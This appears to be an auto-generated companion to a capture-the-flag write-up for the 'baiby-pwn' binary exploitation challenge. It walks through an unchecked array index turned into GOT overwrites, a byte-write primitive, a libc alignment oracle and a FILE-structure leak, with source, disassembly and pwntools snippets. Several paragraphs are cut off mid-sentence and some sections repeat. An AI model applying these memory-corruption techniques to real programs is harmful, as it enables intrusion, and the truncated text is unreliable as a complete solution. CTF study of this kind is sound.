# baiby-pwn — BlackHat MEA Quals 2026 (pwn)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DA30F1EC901EEAB3`
> Repository: silentzer0/BlackHat-MEA-Quals-2026-Writeups
> Original path: pwn/baiby-pwn/README.md
> Source: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/baiby-pwn/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Unknown
**Difficulty:** 

## Description

i is a long read from atol() and is never bounds-checked: Primitive: an arbitrary 8-byte write to arr + 8*i, repeatable forever. Because the binary is non-PIE, every target address is a link-time constant.

## Concept

i is a long read from atol() and is never bounds-checked: Primitive: an arbitrary 8-byte write to arr + 8*i, repeatable forever. Because the binary is non-PIE, every target address is a link-time constant.

## Objective

Reproduce the documented solution for baiby-pwn — BlackHat MEA Quals 2026 (pwn) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1.2 The program
- 1.2 The program (command 2)
- 1.3 Memory map that matters
- 1.4 Protections, and the one that shapes the whole exploit

## Tools

python, pwntools, strings, file

## Phases

### analysis: 1.2 The program

i is a long read from atol() and is never bounds-checked: Primitive: an arbitrary 8-byte write to arr + 8*i, repeatable forever. Because the binary is non-PIE, every target address is a link-time constant.

```c
long arr[8];

long getval() {
  char buf[8] = {};
  read(STDIN_FILENO, buf, sizeof(buf)-1);   /* exactly 7 bytes */
  return atol(buf);
}

int main() {
  long i, v;
  setbuf(stdin, NULL); setbuf(stdout, NULL); setbuf(stderr, NULL);
  while (1) {
    switch (getval()) {
      case 1:  i = getval(); v = getval(); arr[i] = v; break;   /* <-- */
      case 2:  memset((void*)arr, 0, sizeof(arr));       break;
      default: return 0;
    }
  }
}
```

### analysis: 1.2 The program (command 2)

i is a long read from atol() and is never bounds-checked: Primitive: an arbitrary 8-byte write to arr + 8*i, repeatable forever. Because the binary is non-PIE, every target address is a link-time constant.

```asm
401291: lea    rcx,[rax*8+0x0]          ; rcx = i*8
401299: lea    rdx,[rip+0x2de0]         ; rdx = &arr  (0x404080)
4012a4: mov    QWORD PTR [rcx+rdx*1],rax
```

### analysis: 1.3 Memory map that matters

Two things fall out immediately: Partial RELRO + non-PIE + lazy binding → the GOT is writable, so any of the five imported functions can be re-pointed at any address, including addresses inside the binary itself*. The three stdout/stdin/stderr symbols are COPY relocations: the binary owns those 8 bytes, libc's stdout variable *is* 0x404040. They are pointers into libc that we can both read (indirectly) and overwrite.

Documented artifact:
0x404000  __stack_chk_fail@got     i = -16
0x404008  setbuf@got               i = -15
0x404010  memset@got               i = -14
0x404018  read@got                 i = -13
0x404020  atol@got                 i = -12
0x404028  __data_start
0x404040  stdout   <- COPY relocation, holds &_IO_2_1_stdout_
0x404050  stdin    <- COPY relocation, holds &_IO_2_1_stdin_
0x404060  stderr   <- COPY relocation, holds &_IO_2_1_stderr_
0x404080  arr[0]                   i = 0

### exploitation: 1.4 Protections, and the one that shapes the whole exploit

launcher.c is not decoration: Only two paths on the whole filesystem may be execve'd, and NO_NEW_PRIVS makes the restriction unshakeable. system("/bin/sh") and every one-gadget are dead. The payload has to be open() → read() → write() in-process. And the flag file is named after its own contents: The deployed instances hand out a *dynamic* flag, so the md5 in the filename is different for every instance and cannot be precomputed. It has to be listed at runtime — the reason listdir.py exists.

```c
struct landlock_ruleset_attr ruleset = { .handled_access_fs = LANDLOCK_ACCESS_FS_EXECUTE };
allow_exec(ruleset_fd, "/app/baiby-pwn");
allow_exec(ruleset_fd, "/lib64/ld-linux-x86-64.so.2");
prctl(PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0);
landlock_restrict_self(ruleset_fd, 0);
```

### exploitation: 1.4 Protections, and the one that shapes the whole exploit (command 2)

launcher.c is not decoration: Only two paths on the whole filesystem may be execve'd, and NO_NEW_PRIVS makes the restriction unshakeable. system("/bin/sh") and every one-gadget are dead. The payload has to be open() → read() → write() in-process. And the flag file is named after its own contents: The deployed instances hand out a *dynamic* flag, so the md5 in the filename is different for every instance and cannot be precomputed. It has to be listed at runtime — the reason listdir.py exists.

Documented artifact:
RUN echo "<REDACTED_FLAG>" > /flag.txt \
    && mv /flag.txt /flag-$(md5sum /flag.txt | awk '{print $1}').txt

### exploitation: 2.1 The write primitive, in exploit terms

getval() reads exactly 7 bytes, so each "field" of the menu is 7 bytes padded with NULs. One arbitrary write is three fields:

```python
def field(value):                     # 7-byte menu field
    return str(value).encode().ljust(7, b"\0")

def oob_write(io, address, value):    # arr[(address-0x404080)/8] = value
    io.send(field(1) + field((address - ARR)//8) + field(value))
```

### analysis: 2.2 Upgrade #1 — recursive `main`

Point memset@got at main (0x401211). Menu option 2 now *re-enters* main instead of clearing arr, and main's prologue re-executes the three setbuf() calls: Three call sites, and rax is a value we control — it is loaded from a COPY relocation slot that our arr[i] = v primitive can overwrite.

```asm
40121d: mov rax,QWORD PTR [rip+...]   ; rax = *0x404050   (stdin  COPY reloc)
401229: mov rdi,rax
40122c: call setbuf@plt
401231: mov rax,QWORD PTR [rip+...]   ; rax = *0x404040   (stdout COPY reloc)
401240: call setbuf@plt
401245: mov rax,QWORD PTR [rip+...]   ; rax = *0x404060   (stderr COPY reloc)
401254: call setbuf@plt
```

### analysis: 2.3 Upgrade #2 — `raw7`, a write of *bytes* (not just qwords)

Point setbuf@got into the middle of getval: So oob_write(STDIN_COPY, X); oob_write(SETBUF_GOT, 0x4011DD) turns the next setbuf(stdin, NULL) into read(0, X, 7) — 7 arbitrary bytes at an arbitrary address, which is what lets us plant ROP chains and strings in .bss. Entering at 0x4011E2 instead skips mov edx, 7, so rdx keeps whatever the caller left in it. Reached through menu option 2, that is 0x40 from the memset(arr, 0, 0x40) setup — a 64-byte write in one shot. getval's epilogue then fails its

```asm
4011dd: mov edx,0x7          ; <- GETVAL_RAW7
4011e2: mov rsi,rax          ; <- MOV_RSI_READ   (rax = the "FILE*" we chose)
4011e5: mov edi,0x0
4011ea: call read@plt        ; read(0, rax, 7)
```

### analysis: 3.1 The intended route, and why it is 4096 guesses on the remote

The classic move here is a partial overwrite of atol@got. Since atol is already resolved, only the low bytes have to be corrected to reach another libc function. raw7 can write a short count if the bytes arrive in their own read(), so writing 3 bytes over atol@got retargets it anywhere in the same 16 MiB window — e.g. vprintf (atol+0x3C1D0). With atol → vprintf, the menu input becomes a format string, and rsi/rdx still hold pointers under our control, so 2%1$p both selects menu item 2 *and* prin

```python
candidates = list(range(0, 0x1000000, 0x200000))   # 8 candidates
...
if libc_base & 0x1FFFFF: raise Retry("libc is not 2 MiB aligned")
```

### analysis: 3.2 Proving the alignment instead of guessing at it — `oracle.py`

atoi (libc+0x46660) and atol (libc+0x46680) live in the same 64 KiB block. A 2-byte patch of atol@got therefore only has to guess bits 12..15 — and atoi behaves identically to atol for the menu's decimal input, so a correct guess leaves the process fully alive while a wrong one jumps into random libc code and dies. A clean binary oracle: 1-in-16 on the remote, exactly what page alignment predicts. Assumption falsified, and the fix is now obvious: stay inside one 64 KiB block.

```bash
python3 oracle.py NIB=0x6 N=32 LOCAL     ->  survived 10/10   (2 MiB aligned)
python3 oracle.py NIB=0x6 N=32           ->  survived 1/32    (page aligned)
```

### analysis: 3.3 The leak that ships — FSOP through a COPY relocation (`fsop.py`)

_IO_2_1_stdout_, _IO_2_1_stdin_ and _IO_2_1_stderr_ all live in the same 64 KiB block of libc. So aiming the stderr COPY relocation at _IO_2_1_stdout_ is a 2-byte patch: 1/16, not 1/4096. Then rewrite that FILE structure so flushing it prints the GOT: Delivered with the 64-byte variant of raw7 (entry at 0x4011E2, rdx = 0x40 inherited from the memset call setup) — one read(), one shot. Finally, put setbuf@got back to its own lazy PLT stub (0x401040: endbr64; push 1; jmp PLT0). That re-resolves th

```python
def fake_file():                    # first 0x40 bytes of _IO_2_1_stdout_
    return flat(
        0xFBAD0000 | _IO_USER_BUF | _IO_CURRENTLY_PUTTING | _IO_IS_APPENDING,
        GOT_DUMP, GOT_DUMP, GOT_DUMP,        # read_ptr / read_end / read_base
        GOT_DUMP,                            # _IO_write_base = 0x404000
        GOT_DUMP + 0x40,                     # _IO_write_ptr
        GOT_DUMP + 0x40,                     # _IO_write_end
        0,                                   # _IO_buf_base (never free()d)
    )
```

### analysis: 3.3 The leak that ships — FSOP through a COPY relocation (`fsop.py`) (command 2)

_IO_2_1_stdout_, _IO_2_1_stdin_ and _IO_2_1_stderr_ all live in the same 64 KiB block of libc. So aiming the stderr COPY relocation at _IO_2_1_stdout_ is a 2-byte patch: 1/16, not 1/4096. Then rewrite that FILE structure so flushing it prints the GOT: Delivered with the 64-byte variant of raw7 (entry at 0x4011E2, rdx = 0x40 inherited from the memset call setup) — one read(), one shot. Finally, put setbuf@got back to its own lazy PLT stub (0x401040: endbr64; push 1; jmp PLT0). That re-resolves th

Documented artifact:
setbuf(f, NULL) -> _IO_new_file_sync -> _IO_do_write -> write(1, 0x404000, 0x40)

## Lessons Learned

- Your local harness is part of your threat model.
- Executing ld.so directly changed libc's alignment and silently invalidated the exploit's central assumption.
- The 1000× difference in brute-force cost was invisible until it was measured with a dedicated oracle.
- Sanity checks can hide the hit.
- if libc_base & 0x1FFFFF: raise Retry was discarding every *correct* leak on the remote.
- When a probabilistic exploit reports 100% failure, suspect the validator before the primitive.

## Source

- Repository: `silentzer0/BlackHat-MEA-Quals-2026-Writeups`
- Path: `pwn/baiby-pwn/README.md`
- Commit: `5d4a24c41fa92d292ebdf54de5c030b1b0e54f78`
- URL: https://github.com/silentzer0/BlackHat-MEA-Quals-2026-Writeups/blob/5d4a24c41fa92d292ebdf54de5c030b1b0e54f78/pwn/baiby-pwn/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
